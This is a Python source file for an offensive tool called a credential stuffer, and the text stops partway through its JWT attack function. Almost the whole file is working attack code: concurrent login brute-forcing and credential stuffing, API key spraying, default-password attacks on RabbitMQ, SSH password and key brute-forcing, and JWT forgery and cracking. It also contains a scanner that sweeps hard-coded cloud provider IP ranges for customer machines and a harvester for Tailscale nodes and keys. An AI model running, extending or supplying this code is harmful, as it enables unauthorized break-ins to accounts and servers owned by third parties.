#!/usr/bin/env python3
"""
Ssophiz Credential Stuffer v5.0 - Ultimate Edition
==================================================
Enhanced with JWT attacks, session hijacking, OAuth/SSO testing, cloud credential testing, and Kubernetes secret extraction.
Learned from Docker FinLab attack (30+ containers, 20+ credentials discovered).

Usage:
    python stuffer.py --target URL --creds FILE [options]
    python stuffer.py --mode jwt --target URL --token JWT --attack none
    python stuffer.py --mode cloud --provider aws --extract-metadata
"""

import argparse
import json
import os
import sys
import time
import socket
import threading
import hashlib

try:
    import requests
except ImportError:  # ARTEX workers ship without requests and cannot reach a package index
    if '__file__' in globals():
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), 'vendor'))
    import requests
from datetime import datetime, timedelta
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Dict, Optional, Tuple
import re
import glob
import subprocess
import base64

# Optional imports
try:
    import paramiko
    PARAMIKO_AVAILABLE = True
except ImportError:
    PARAMIKO_AVAILABLE = False

try:
    import pexpect
    PEXPECT_AVAILABLE = True
except ImportError:
    PEXPECT_AVAILABLE = False

try:
    import aiohttp
    ASYNCIO_AVAILABLE = True
except ImportError:
    ASYNCIO_AVAILABLE = False


# ============================================================================
# CONFIGURATION
# ============================================================================

VERSION = "5.0.0"
DEFAULT_WORKERS = 50
DEFAULT_TIMEOUT = 5
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
]

# Common API endpoints to probe
API_ENDPOINTS = [
    '/api/v1/users', '/api/v2/users', '/api/users',
    '/graphql', '/api/graphql', '/v1/graphql',
    '/admin', '/admin/login', '/administrator',
    '/login', '/signin', '/auth', '/auth/login',
    '/api/v1/auth', '/api/v2/auth', '/auth/token',
    '/health', '/status', '/ping', '/version',
    '/api/v1/health', '/api/status',
    '/swagger.json', '/api-docs', '/v1/api-docs',
]

# Common login form field names
LOGIN_FIELDS = {
    'username': ['username', 'user', 'email', 'login', 'userid', 'user_id', 'account'],
    'password': ['password', 'pass', 'pwd', 'passwd', 'secret', 'token'],
}

# Common API key header names
API_KEY_HEADERS = [
    'Authorization', 'X-API-Key', 'X-Api-Key', 'api-key',
    'X-Authorization', 'apikey', 'Access-Token', 'Authorization-Token',
]


# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================

def log(msg: str, verbose: bool = True):
    """Print timestamped log message"""
    if verbose:
        ts = datetime.now().strftime("%H:%M:%S")
        print(f"[{ts}] {msg}", flush=True)


def load_file_lines(filepath: str) -> List[str]:
    """Load non-empty, non-comment lines from file"""
    if not os.path.exists(filepath):
        return []
    with open(filepath, 'r', encoding='utf-8', errors='replace') as f:
        return [line.strip() for line in f if line.strip() and not line.startswith('#')]


def save_json(data: dict, filepath: str):
    """Save data as JSON"""
    with open(filepath, 'w', encoding='utf-8') as f:
        json.dump(data, f, indent=2, ensure_ascii=False)


def write_success_marker(target: str, details: str, coord_dir: str = None):
    """Write success marker file for external tool integration"""
    filename = f"SUCCESS_{target.replace('.', '_').replace(':', '_')}.txt"
    filepath = os.path.join(coord_dir or '.', filename)
    with open(filepath, 'a') as f:
        f.write(f"{details}\n")


def read_coord_in(coord_dir: str) -> List[str]:
    """Read coordinator incoming messages"""
    filepath = os.path.join(coord_dir, "COORD_in.txt")
    return load_file_lines(filepath) if os.path.exists(filepath) else []


def write_coord_out(msg: str, coord_dir: str, instance: str):
    """Write coordinator outgoing message"""
    filepath = os.path.join(coord_dir, f"COORD_{instance}.txt")
    with open(filepath, 'a') as f:
        f.write(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}\n")


def update_status(status: str, coord_dir: str, instance: str):
    """Update instance status file"""
    filepath = os.path.join(coord_dir, f"STATUS_{instance}.txt")
    with open(filepath, 'w') as f:
        f.write(status)


# ============================================================================
# PORT SCANNER
# ============================================================================

def scan_port(host: str, port: int, timeout: float = 3.0) -> bool:
    """Check if port is open"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        result = s.connect_ex((host, port))
        s.close()
        return result == 0
    except:
        return False


def scan_ports(targets: List[str], ports: List[int], timeout: float = 3.0, workers: int = 32) -> Dict[str, List[int]]:
    """Scan multiple targets for open ports"""
    results = {}
    
    def scan_target_port(item):
        target, port = item
        if scan_port(target, port, timeout):
            return (target, port)
        return None
    
    items = [(t, p) for t in targets for p in ports]
    
    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = {executor.submit(scan_target_port, item): item for item in items}
        for future in as_completed(futures):
            result = future.result()
            if result:
                target, port = result
                if target not in results:
                    results[target] = []
                results[target].append(port)
    
    return results


# ============================================================================
# AGGRESSIVE WEB ATTACKER (NEW!)
# ============================================================================

class AggressiveWebAttacker:
    """Aggressive web attacker with API key injection, Basic Auth, and endpoint discovery"""
    
    def __init__(self, timeout: int = 5, verbose: bool = True):
        self.timeout = timeout
        self.verbose = verbose
        self._baseline = {}
        self._login_baseline = {}
        self._discovery_baseline = {}
        self.request_count = 0
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': USER_AGENTS[0],
            'Accept': 'application/json, text/plain, */*',
        })
    
    def auth_baseline(self, url: str) -> Optional[Tuple[int, int]]:
        """(status, body length) of an unauthenticated GET, cached per URL.

        An endpoint that already answers without credentials proves nothing
        about a credential, so only a 401/403 baseline makes a later 2xx a success.
        """
        if url not in self._baseline:
            self.request_count += 1
            try:
                response = self.session.get(url, timeout=self.timeout)
                self._baseline[url] = (response.status_code, len(response.text))
            except Exception:
                self._baseline[url] = None
        return self._baseline[url]

    def discovery_baseline(self, base_url: str) -> Optional[Tuple[int, int]]:
        """(status, body length) of a made-up path, cached per base URL.

        An SPA answers every unknown route with the same 200 shell, which used
        to be reported as dozens of discovered endpoints."""
        if base_url not in self._discovery_baseline:
            self.request_count += 1
            try:
                response = self.session.get(f'{base_url.rstrip("/")}/__baseline__', timeout=self.timeout)
                self._discovery_baseline[base_url] = (response.status_code, len(response.text))
            except Exception:
                self._discovery_baseline[base_url] = None
        return self._discovery_baseline[base_url]

    def discover_endpoints(self, base_url: str) -> List[str]:
        """Discover API endpoints"""
        log(f"Discovering endpoints on {base_url}...", self.verbose)
        found = []
        
        def probe_endpoint(endpoint: str):
            url = base_url.rstrip('/') + endpoint
            try:
                self.request_count += 1
                response = self.session.get(url, timeout=self.timeout)
                baseline = self.discovery_baseline(base_url)
                if response.status_code < 500 and (response.status_code, len(response.text)) != baseline:
                    return (endpoint, response.status_code, len(response.text))
            except:
                pass
            return None
        
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = {executor.submit(probe_endpoint, ep): ep for ep in API_ENDPOINTS}
            for future in as_completed(futures):
                result = future.result()
                if result:
                    endpoint, status, size = result
                    found.append(endpoint)
                    log(f"  [+] Found: {endpoint} (status={status}, size={size})", self.verbose)
        
        return found
    
    def login_baseline(self, login_url: str, username_field: str, password_field: str):
        """Answer the login gives a made-up account, cached per URL.

        Any 2xx mentioning "success" or "token" used to count as a hit, which
        an SPA shell passes on every single attempt."""
        if login_url not in self._login_baseline:
            self.request_count += 1
            try:
                self._login_baseline[login_url] = self.session.post(
                    login_url, json={username_field: '__baseline__', password_field: '__baseline__'}, timeout=self.timeout)
            except Exception:
                self._login_baseline[login_url] = None
        return self._login_baseline[login_url]

    def test_api_key(self, url: str, api_key: str, method: str = 'GET') -> Tuple[bool, str]:
        """Test API key in various headers with aggressive detection"""
        baseline = self.auth_baseline(url)
        if baseline is None:
            return False, "Connection failed"
        if baseline[0] not in (401, 403):
            return False, f"Endpoint is public (baseline status={baseline[0]}): an API key proves nothing here"
        for header in API_KEY_HEADERS:
            headers = {header: api_key}
            if header == 'Authorization':
                headers[header] = f'Bearer {api_key}'
            
            try:
                response = self.session.request(method, url, headers=headers, timeout=self.timeout)
                content = response.text
                
                # Aggressive success detection
                if response.status_code in [200, 201]:
                    # Check for JSON data (real API response)
                    if content.strip().startswith('{') or content.strip().startswith('['):
                        try:
                            import json
                            data = json.loads(content)
                            if isinstance(data, dict) and len(data) > 0:
                                return True, f"Header: {header}, JSON data: {len(data)} keys"
                            elif isinstance(data, list) and len(data) > 0:
                                return True, f"Header: {header}, JSON array: {len(data)} items"
                        except:
                            pass
                    
                    # Check for meaningful content size
                    if len(content) > 100 and not '<html' in content.lower():
                        return True, f"Header: {header}, Size: {len(content)} bytes"
                    
                    # Check for success indicators
                    content_lower = content.lower()
                    if any(ind in content_lower for ind in ['welcome', 'dashboard', 'user', 'token', 'success', 'admin', 'dept', 'role']):
                        return True, f"Header: {header}, Indicator found"
                    
                    # Check for auth failure
                    if any(ind in content_lower for ind in ['unauthorized', 'invalid token', 'bad request', '401', '403']):
                        continue  # Try next header
            except Exception as e:
                continue
        
        return False, "No successful API key authentication"
    
    def test_basic_auth(self, url: str, username: str, password: str) -> Tuple[bool, str]:
        """Test HTTP Basic Authentication with strict detection"""
        baseline = self.auth_baseline(url)
        if baseline is None:
            return False, "Connection failed"
        if baseline[0] not in (401, 403):
            return False, f"No Basic Auth challenge (baseline status={baseline[0]})"
        try:
            credentials = f"{username}:{password}"
            encoded = base64.b64encode(credentials.encode()).decode()
            headers = {'Authorization': f'Basic {encoded}'}
            
            self.request_count += 1
            response = self.session.get(url, headers=headers, timeout=self.timeout)
            content = response.text
            
            if response.status_code in [200, 201]:
                # Strict check: must have meaningful content
                if len(content) > 50:
                    # Check for JSON or meaningful data
                    if content.strip().startswith('{') or content.strip().startswith('['):
                        return True, f"Basic Auth successful (JSON data, {len(content)} bytes)"
                    # Check for non-HTML content
                    if '<html' not in content.lower() and '<!doctype' not in content.lower():
                        return True, f"Basic Auth successful (status={response.status_code}, {len(content)} bytes)"
                    # Check for success indicators in HTML
                    if any(ind in content.lower() for ind in ['welcome', 'dashboard', 'logout', 'user']):
                        return True, f"Basic Auth successful (indicator found)"
                return False, "Response too small or generic"
            elif response.status_code == 401:
                return False, "401 Unauthorized"
        except Exception as e:
            return False, str(e)[:200]
        
        return False, "Connection failed"
    
    def test_api_key_endpoints(self, base_url: str, api_keys: List[str]) -> List[Dict]:
        """Test API keys against discovered endpoints"""
        results = []
        endpoints = self.discover_endpoints(base_url)
        
        if not endpoints:
            # Use common endpoints
            endpoints = ['/api/v1/users', '/graphql', '/health', '/']
        
        for api_key in api_keys:
            for endpoint in endpoints:
                url = base_url.rstrip('/') + endpoint
                success, msg = self.test_api_key(url, api_key)
                
                if success:
                    result = {
                        'url': url,
                        'api_key': api_key,
                        'method': 'api_key',
                        'message': msg,
                        'timestamp': datetime.now().isoformat()
                    }
                    results.append(result)
                    log(f"[+] API KEY SUCCESS: {url} - {msg}", self.verbose)
        
        return results
    
    def brute_force_login(self, base_url: str, credentials: List[Tuple[str, str]], 
                         username_field: str = 'username', password_field: str = 'password') -> List[Dict]:
        """Brute force login with discovered form fields"""
        results = []
        
        # First, try to find login page
        login_url = None
        for endpoint in ['/login', '/signin', '/auth/login', '/api/v1/auth/login']:
            url = base_url.rstrip('/') + endpoint
            try:
                self.request_count += 1
                response = self.session.get(url, timeout=self.timeout)
                if response.status_code == 200:
                    login_url = url
                    break
            except:
                continue
        
        if not login_url:
            login_url = base_url
        
        def test_creds(user: str, password: str):
            data = {username_field: user, password_field: password}
            try:
                self.request_count += 1
                response = self.session.post(login_url, json=data, timeout=self.timeout)
                
                success, msg = ConcurrentWebTester.judge(
                    response, self.login_baseline(login_url, username_field, password_field))
                if success:
                    return True, msg
            except:
                pass
            
            return False, "Failed"
        
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = {executor.submit(test_creds, user, pwd): (user, pwd) for user, pwd in credentials}
            for future in as_completed(futures):
                success, msg = future.result()
                if success:
                    user, pwd = futures[future]
                    results.append({
                        'url': login_url,
                        'username': user,
                        'password': pwd,
                        'method': 'web_login',
                        'message': msg,
                        'timestamp': datetime.now().isoformat()
                    })
                    log(f"[+] LOGIN SUCCESS: {user}@{login_url} - {msg}", self.verbose)
        
        return results


# ============================================================================
# RABBITMQ ATTACKER (NEW!)
# ============================================================================

class RabbitMQAttacker:
    """RabbitMQ management UI and API attacker"""
    
    def __init__(self, timeout: int = 5, verbose: bool = True):
        self.timeout = timeout
        self.verbose = verbose
        self.session = requests.Session()
    
    def test_management_ui(self, host: str, port: int = 15672, 
                          username: str = 'guest', password: str = 'guest') -> Tuple[bool, str]:
        """Test RabbitMQ Management UI"""
        url = f"http://{host}:{port}"
        
        try:
            # Test login
            response = self.session.post(
                f"{url}/api/login",
                json={'username': username, 'password': password},
                timeout=self.timeout
            )
            
            if response.status_code == 200:
                return True, f"RabbitMQ login successful (status={response.status_code})"
            elif response.status_code == 401:
                return False, "401 Unauthorized"
        except Exception as e:
            return False, str(e)[:200]
        
        return False, "Connection failed"
    
    def attack(self, host: str, port: int = 15672, credentials: List[Tuple[str, str]] = None) -> List[Dict]:
        """Attack RabbitMQ with credential list"""
        results = []
        
        # Default credentials to try
        if not credentials:
            credentials = [
                ('guest', 'guest'),
                ('admin', 'admin'),
                ('rabbitmq', 'rabbitmq'),
            ]
        
        for user, pwd in credentials:
            success, msg = self.test_management_ui(host, port, user, pwd)
            if success:
                results.append({
                    'host': host,
                    'port': port,
                    'username': user,
                    'password': pwd,
                    'method': 'rabbitmq',
                    'message': msg,
                    'timestamp': datetime.now().isoformat()
                })
                log(f"[+] RABBITMQ SUCCESS: {user}@{host}:{port} - {msg}", self.verbose)
        
        return results


# ============================================================================
# SUPPLY CHAIN DISCOVERY
# ============================================================================

class SupplyChainScanner:
    """Discover targets through cloud providers and partnerships"""
    
    def __init__(self, cloud_provider: str = 'ncp', api_key: str = None, verbose: bool = True):
        self.cloud_provider = cloud_provider
        self.api_key = api_key
        self.verbose = verbose
        self.discovered_targets = []
    
    def discover_from_cloud(self, max_targets: int = 100) -> List[Dict]:
        """Discover targets hosted on cloud provider"""
        log(f"Scanning {self.cloud_provider} for customer instances...", self.verbose)
        
        targets = []
        
        if self.cloud_provider == 'ncp':
            targets.extend(self._scan_ncp_instances(max_targets))
        elif self.cloud_provider == 'aws':
            targets.extend(self._scan_aws_instances(max_targets))
        
        self.discovered_targets.extend(targets)
        log(f"Discovered {len(targets)} potential targets from {self.cloud_provider}", self.verbose)
        
        return targets
    
    def _scan_ncp_instances(self, max_targets: int) -> List[Dict]:
        """Scan NCP for customer instances"""
        targets = []
        
        ncp_ranges = [
            '49.50.128.0/24', '49.50.131.0/24', '49.50.132.0/24',
            '101.79.27.0/24', '101.79.30.0/24', '175.45.194.0/24',
            '211.188.48.0/24', '211.188.53.0/24', '211.233.196.0/24',
            '223.130.139.0/24', '223.130.154.0/24'
        ]
        
        for cidr in ncp_ranges:
            try:
                import ipaddress
                network = ipaddress.ip_network(cidr, strict=False)
                ips = [str(ip) for ip in list(network)[:5]]
                
                for ip in ips:
                    if len(targets) >= max_targets:
                        break
                    
                    if scan_port(ip, 22, timeout=2.0):
                        targets.append({
                            'ip': ip,
                            'source': f'ncp_{cidr}',
                            'service': 'ssh',
                            'confidence': 0.7
                        })
                    
                    if scan_port(ip, 80, timeout=2.0) or scan_port(ip, 443, timeout=2.0):
                        targets.append({
                            'ip': ip,
                            'source': f'ncp_{cidr}',
                            'service': 'web',
                            'confidence': 0.6
                        })
            except Exception as e:
                log(f"Error scanning {cidr}: {e}", self.verbose)
                continue
        
        return targets
    
    def _scan_aws_instances(self, max_targets: int) -> List[Dict]:
        return []


# ============================================================================
# TAILSCALE SCANNER
# ============================================================================

class TailscaleScanner:
    """Scan Tailscale networks for SSH keys and users"""
    
    def __init__(self, api_key: str, verbose: bool = True):
        self.api_key = api_key
        self.verbose = verbose
        self.tailnet = None
        self.nodes = []
    
    def scan_tailnet(self) -> List[Dict]:
        """Scan Tailscale network for nodes"""
        log("Scanning Tailscale network...", self.verbose)
        
        try:
            response = requests.get(
                'https://api.tailscale.com/api/v2/tailnet',
                headers={'Authorization': f'Bearer {self.api_key}'},
                timeout=30
            )
            
            if response.status_code == 200:
                data = response.json()
                self.tailnet = data.get('tailnet')
                log(f"Found tailnet: {self.tailnet}", self.verbose)
                
                response = requests.get(
                    f'https://api.tailscale.com/api/v2/tailnet/{self.tailnet}/devices',
                    headers={'Authorization': f'Bearer {self.api_key}'},
                    timeout=30
                )
                
                if response.status_code == 200:
                    devices = response.json().get('devices', [])
                    
                    for device in devices:
                        node = {
                            'name': device.get('name'),
                            'ip': device.get('addresses', [''])[0] if device.get('addresses') else '',
                            'os': device.get('os'),
                            'users': self._extract_users(device),
                            'ssh_keys': self._extract_ssh_keys(device),
                            'source': 'tailscale'
                        }
                        self.nodes.append(node)
                    
                    log(f"Found {len(self.nodes)} Tailscale nodes", self.verbose)
                    
        except Exception as e:
            log(f"Error scanning Tailscale: {e}", self.verbose)
        
        return self.nodes
    
    def _extract_users(self, device: dict) -> List[str]:
        users = []
        metadata = device.get('labels', {})
        for key, value in metadata.items():
            if 'user' in key.lower() or 'admin' in key.lower():
                users.append(value)
        return users
    
    def _extract_ssh_keys(self, device: dict) -> List[str]:
        keys = []
        for field in ['labels', 'tags', 'metadata']:
            if field in device:
                for key, value in device[field].items():
                    if 'ssh' in key.lower() or 'key' in key.lower():
                        keys.append(value)
        return keys


# ============================================================================
# SSH TESTER
# ============================================================================

class SSHTester:
    """SSH credential tester with key and password support"""
    
    def __init__(self, timeout: int = 10, connect_timeout: int = 8):
        self.timeout = timeout
        self.connect_timeout = connect_timeout
    
    def test_key(self, host: str, port: int, username: str, key_path: str) -> Tuple[bool, str]:
        """Test SSH key authentication"""
        if not PARAMIKO_AVAILABLE:
            return False, "paramiko not installed"
        
        if not os.path.exists(key_path):
            return False, f"key not found: {key_path}"
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            key = paramiko.RSAKey.from_private_key_file(key_path)
            
            client.connect(
                hostname=host,
                port=port,
                username=username,
                pkey=key,
                timeout=self.connect_timeout,
                auth_timeout=self.timeout
            )
            
            stdin, stdout, stderr = client.exec_command('id; hostname; echo BATTERY_OK')
            output = stdout.read().decode('utf-8', errors='replace')
            client.close()
            
            if 'BATTERY_OK' in output:
                return True, output[:500]
            return False, output[:500]
            
        except Exception as e:
            return False, str(e)[:200]
    
    def test_password(self, host: str, port: int, username: str, password: str) -> Tuple[bool, str]:
        """Test SSH password authentication"""
        if not PEXPECT_AVAILABLE:
            return False, "pexpect not installed"
        
        try:
            cmd = (f"ssh -p {port} -o StrictHostKeyChecking=no "
                   f"-o UserKnownHostsFile=/dev/null "
                   f"-o ConnectTimeout={self.connect_timeout} "
                   f"-o NumberOfPasswordPrompts=1 "
                   f"{username}@{host} 'id; hostname; echo BATTERY_OK'")
            
            child = pexpect.spawn(cmd, timeout=25, encoding='utf-8', codec_errors='replace')
            
            try:
                i = child.expect(['[Pp]assword:', 'BATTERY_OK', pexpect.EOF, pexpect.TIMEOUT])
                
                if i == 0:
                    child.sendline(password)
                    j = child.expect(['BATTERY_OK', '[Pp]assword:', 'Permission denied', pexpect.EOF, pexpect.TIMEOUT])
                    output = (child.before or '') + str(child.after or '')
                    
                    if j == 0:
                        child.close()
                        return True, output[:500]
                    elif j == 2:
                        child.close()
                        return False, output[:500]
                
                output = (child.before or '') + str(child.after or '')
                child.close()
                return 'BATTERY_OK' in output, output[:500]
                
            except Exception as e:
                child.close()
                return False, str(e)[:200]
                
        except Exception as e:
            return False, str(e)[:200]


# ============================================================================
# WEB TESTER
# ============================================================================

class WebTester:
    """Web credential tester with HTTP POST"""
    
    def __init__(self, timeout: int = 5, verbose: bool = True):
        self.timeout = timeout
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': USER_AGENTS[0],
            'Accept': 'application/json, text/plain, */*',
        })
    
    def test_login(self, url: str, username: str, password: str,
                  username_field: str = 'username', password_field: str = 'password',
                  success_indicators: List[str] = None, failure_indicators: List[str] = None) -> Tuple[bool, str]:
        """Test web login with POST request"""
        
        if success_indicators is None:
            success_indicators = ['welcome', 'dashboard', 'logout', 'home', 'token']
        
        if failure_indicators is None:
            failure_indicators = ['incorrect', 'invalid', 'wrong', 'failed', 'error']
        
        try:
            # Try JSON first
            data = {username_field: username, password_field: password}
            response = self.session.post(url, json=data, timeout=self.timeout)
            
            content = response.text.lower()
            
            # Check for success
            for indicator in success_indicators:
                if indicator in content:
                    return True, f"Success indicator found: {indicator}"
            
            # Check for failure
            for indicator in failure_indicators:
                if indicator in content:
                    return False, f"Failure indicator found: {indicator}"
            
            # Check status code
            if response.status_code in [200, 201]:
                # Possible success
                if 'set-cookie' in response.headers:
                    return True, "Session cookie set (possible success)"
            
        except Exception as e:
            return False, str(e)[:200]
        
        return False, "No clear result"


# ============================================================================
# v5.0: CONCURRENT WEB LOGIN, JWT / SESSION / CLOUD / K8S MODES
# ============================================================================

# The v5.0 modules sit next to this file; -I/-P and embedded interpreters do not add that directory
if '__file__' in globals():  # absent when loaded through exec()/importlib without a location
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

def extract_token(body: str) -> Optional[str]:
    """Pull a JWT out of a login response body"""
    try:
        data = json.loads(body)
    except (TypeError, ValueError):
        return None
    if not isinstance(data, dict):
        return None
    for scope in (data.get('authentication'), data.get('auth'), data.get('data'), data):
        if isinstance(scope, dict):
            for key in ('token', 'access_token', 'id_token', 'jwt'):
                value = scope.get(key)
                if isinstance(value, str) and value.count('.') == 2:
                    return value
    return None


class ConcurrentWebTester(WebTester):
    """WebTester that honours --workers and keeps the issued token - ENHANCED v5.1"""

    def __init__(self, workers: int = DEFAULT_WORKERS, timeout: int = DEFAULT_TIMEOUT, verbose: bool = True):
        super().__init__(timeout=timeout, verbose=verbose)
        self.workers = workers
        # Enhanced User-Agent rotation
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
        ]
        self.session.headers['User-Agent'] = self.user_agents[0]

    def login_request(self, url: str, username: str, password: str,
                      username_field: str = 'username', password_field: str = 'password',
                      try_json: bool = True, try_form: bool = True):
        """Send one login attempt with multiple formats, or None when all fail"""
        creds = {username_field: username, password_field: password}
        results = []
        
        # Parse URL for Origin/Referer headers
        from urllib.parse import urlparse
        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        
        # Try form-urlencoded format first (most common for web logins)
        if try_form:
            try:
                headers = {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Accept': 'text/html,application/json',
                    'Origin': base_url,
                    'Referer': f"{base_url}/login",
                }
                # Use dict for data (requests will encode properly) and disable redirects to catch 302
                resp = self.session.post(
                    url,
                    data={username_field: username, password_field: password},
                    headers=headers,
                    timeout=self.timeout,
                    allow_redirects=False
                )
                results.append(('form', resp))
            except Exception as e:
                log(f"  Form format failed: {e}", False)
        
        # Try JSON format
        if try_json:
            try:
                headers = {'Content-Type': 'application/json', 'Accept': 'application/json'}
                resp = self.session.post(url, json=creds, headers=headers, timeout=self.timeout, allow_redirects=False)
                results.append(('json', resp))
            except Exception as e:
                log(f"  JSON format failed: {e}", False)
        
        # Return best result (302 preferred for redirects, then 2xx, or first available)
        if results:
            # Prefer 302 responses (redirect on successful login)
            for fmt, resp in results:
                if resp.status_code == 302:
                    return resp
            # Prefer 2xx responses
            for fmt, resp in results:
                if 200 <= resp.status_code < 300:
                    return resp
            # Return first result if no 2xx or 302
            return results[0][1]
        
        return None

    @staticmethod
    def judge(response, baseline=None, success_indicators: List[str] = None, failure_indicators: List[str] = None, cookie_name: str = None) -> Tuple[bool, str]:
        """Enhanced success detection with 403 handling, multiple indicators, and cookie-based detection (finance31 style)"""
        content = response.text.lower()
        
        # Expanded success indicators for various frameworks
        success_indicators = success_indicators or [
            'welcome', 'dashboard', 'logout', 'home', 'token', 'authenticated',
            'redirecting', 'redirect', 'session', 'user_id', 'account',
            'login_success', 'success', 'verified', 'valid'
        ]
        
        # Expanded failure indicators
        failure_indicators = failure_indicators or [
            'incorrect', 'invalid', 'wrong password', 'failed', 'error',
            'bad credentials', 'authentication failed', 'unauthorized'
        ]
        
        # Check for issued tokens first (strongest indicator)
        token = extract_token(response.text)
        if token:
            return True, f"JWT token issued ({len(token)} chars)"
        
        # Cookie-based success detection (finance31 style: HTTP 302 + specific cookie)
        if cookie_name:
            if response.status_code == 302:
                set_cookie = response.headers.get('Set-Cookie', '')
                if cookie_name in set_cookie:
                    return True, f"HTTP 302 + {cookie_name} cookie"
        
        # Handle 403 with content analysis (some apps return 403 even on success with CSRF)
        if response.status_code == 403:
            # Check if it's a CSRF issue vs actual rejection
            if 'csrf' in content or 'token' in content:
                return False, "Possible CSRF requirement (HTTP 403)"
            # Check for success indicators even in 403
            for indicator in success_indicators:
                if indicator in content:
                    return True, f"Success indicator in 403: {indicator}"
            return False, f"Rejected (HTTP 403)"
        
        # Handle 401
        if response.status_code == 401:
            return False, f"Unauthorized (HTTP 401)"
        
        # Check failure indicators
        for indicator in failure_indicators:
            if indicator in content:
                return False, f"Failure indicator found: {indicator}"
        
        # Check status code
        if response.status_code not in [200, 201, 302, 301]:
            return False, f"Unexpected status (HTTP {response.status_code})"
        
        # Check success indicators
        positive = next((indicator for indicator in success_indicators if indicator in content), None)
        if not positive:
            # Check for redirect (common on successful login)
            if 'location' in response.headers:
                return True, f"Redirect to: {response.headers['location']}"
            return False, "No clear result"
        
        # Baseline comparison (only if baseline exists and has same status)
        if baseline is not None and baseline.status_code == response.status_code:
            if baseline.text == response.text:
                return False, "Same answer as for a made-up account"
        
        return True, f"Success indicator found: {positive}"

    def test_many(self, url: str, credentials: List[Tuple[str, str]],
                  username_field: str = 'username', password_field: str = 'password',
                  success_indicators: List[str] = None, failure_indicators: List[str] = None,
                  cookie_name: str = None) -> Tuple[List[Dict], int]:
        """Test all credentials concurrently. Returns (successes, attempts)."""
        results = []
        baseline = self.login_request(url, '__baseline__', '__baseline__', username_field, password_field)

        def attempt(user: str, password: str):
            response = self.login_request(url, user, password, username_field, password_field)
            if response is None:
                return user, password, False, "Connection failed", None
            success, msg = self.judge(response, baseline, success_indicators, failure_indicators, cookie_name)
            return user, password, success, msg, extract_token(response.text)

        with ThreadPoolExecutor(max_workers=self.workers) as executor:
            for user, password, success, msg, token in executor.map(lambda pair: attempt(*pair), credentials):
                if success:
                    results.append({
                        'url': url,
                        'username': user,
                        'password': password,
                        'token': token,
                        'method': 'web_login',
                        'message': msg,
                        'timestamp': datetime.now().isoformat()
                    })
                    log(f"[+] LOGIN SUCCESS: {user} - {msg}" + (" (token captured)" if token else ""), self.verbose)

        return results, len(credentials)


def run_jwt_attacks(args) -> List[Dict]:
    """JWT attacks (v5.0) on --token or on every token captured by an earlier web attack.
    --target is a URL that normally requires the token."""
    from jwt_attacks import JWTAttacker, parse_claims
    attacker = JWTAttacker(timeout=DEFAULT_TIMEOUT)

    tokens = [args.token] if args.token else []
    if args.tokens_from:
        with open(args.tokens_from, 'r', encoding='utf-8') as f:
            tokens += [r['token'] for r in json.load(f).get('results', []) if r.get('token')]
    tokens = list(dict.fromkeys(tokens))
    wanted = [a.strip() for a in args.attack.split(',')] if args.attack else ['none', 'manipulate', 'crack', 'key-confusion', 'jwk']
    claims = parse_claims(args.set_claim)

    results = []
    known_key = None
    for token in tokens:
        decoded = attacker.decode_token(token)
        log(f"\n[*] Token: alg={decoded['header'].get('alg')} header={json.dumps(decoded['header'])}", args.verbose)
        log(f"[*] Issued to: email={json.dumps(decoded['payload'].get('data', {}).get('email'))} "
            f"role={json.dumps(decoded['payload'].get('data', {}).get('role'))}", args.verbose)
        for attack in wanted:
            started = time.time()
            if attack == 'none':
                outcome = attacker.attack_none(token, args.target, claims)
            elif attack == 'manipulate':
                if not claims:
                    continue  # nothing to rewrite without --set-claim
                outcome = attacker.attack_manipulate(token, claims, args.target)
            elif attack == 'crack':
                outcome = attacker.attack_crack(token, args.wordlist, args.target)
            elif attack == 'key-confusion':
                outcome = attacker.attack_key_confusion(token, args.target, claims, args.public_key)
                if outcome.get('secret_used') is not None:
                    known_key = outcome['secret_used']
            elif attack == 'jwk':
                outcome = attacker.attack_jwk_injection(token, args.target, claims)
            else:
                outcome = {'attack': attack, 'success': False, 'note': f'unknown attack: {attack}'}
            outcome['seconds'] = round(time.time() - started, 4)
            results.append(outcome)
            detail = ''
            if outcome.get('variant'):
                detail = f" via {outcome['variant']}"
            elif outcome.get('cracked_secret') is not None:
                detail = f" secret={outcome['cracked_secret']!r}"
            elif outcome.get('note'):
                detail = f" ({outcome['note']})"
            verdict = 'ACCEPTED' if outcome['success'] else 'rejected'
            if outcome['success'] and not outcome.get('verified', True):
                verdict += ' (UNVERIFIED: the target also accepts tokens with an invalid signature)'
            log(f"[{'+' if outcome['success'] else '-'}] {attack}: {verdict}{detail} ({outcome['seconds']}s)", args.verbose)
            if outcome.get('tested'):
                log(f"    baseline={outcome['baseline']['status']} tried={[(t['variant'], t['status']) for t in outcome['tested']]}", args.verbose)
        if known_key is not None and claims and 'manipulate' in wanted:
            # With the secret recovered by key confusion the rewritten claims can be signed properly
            outcome = attacker.attack_manipulate(token, claims, args.target, key=known_key)
            outcome.update(seconds=0.0, attack='manipulate_signed')
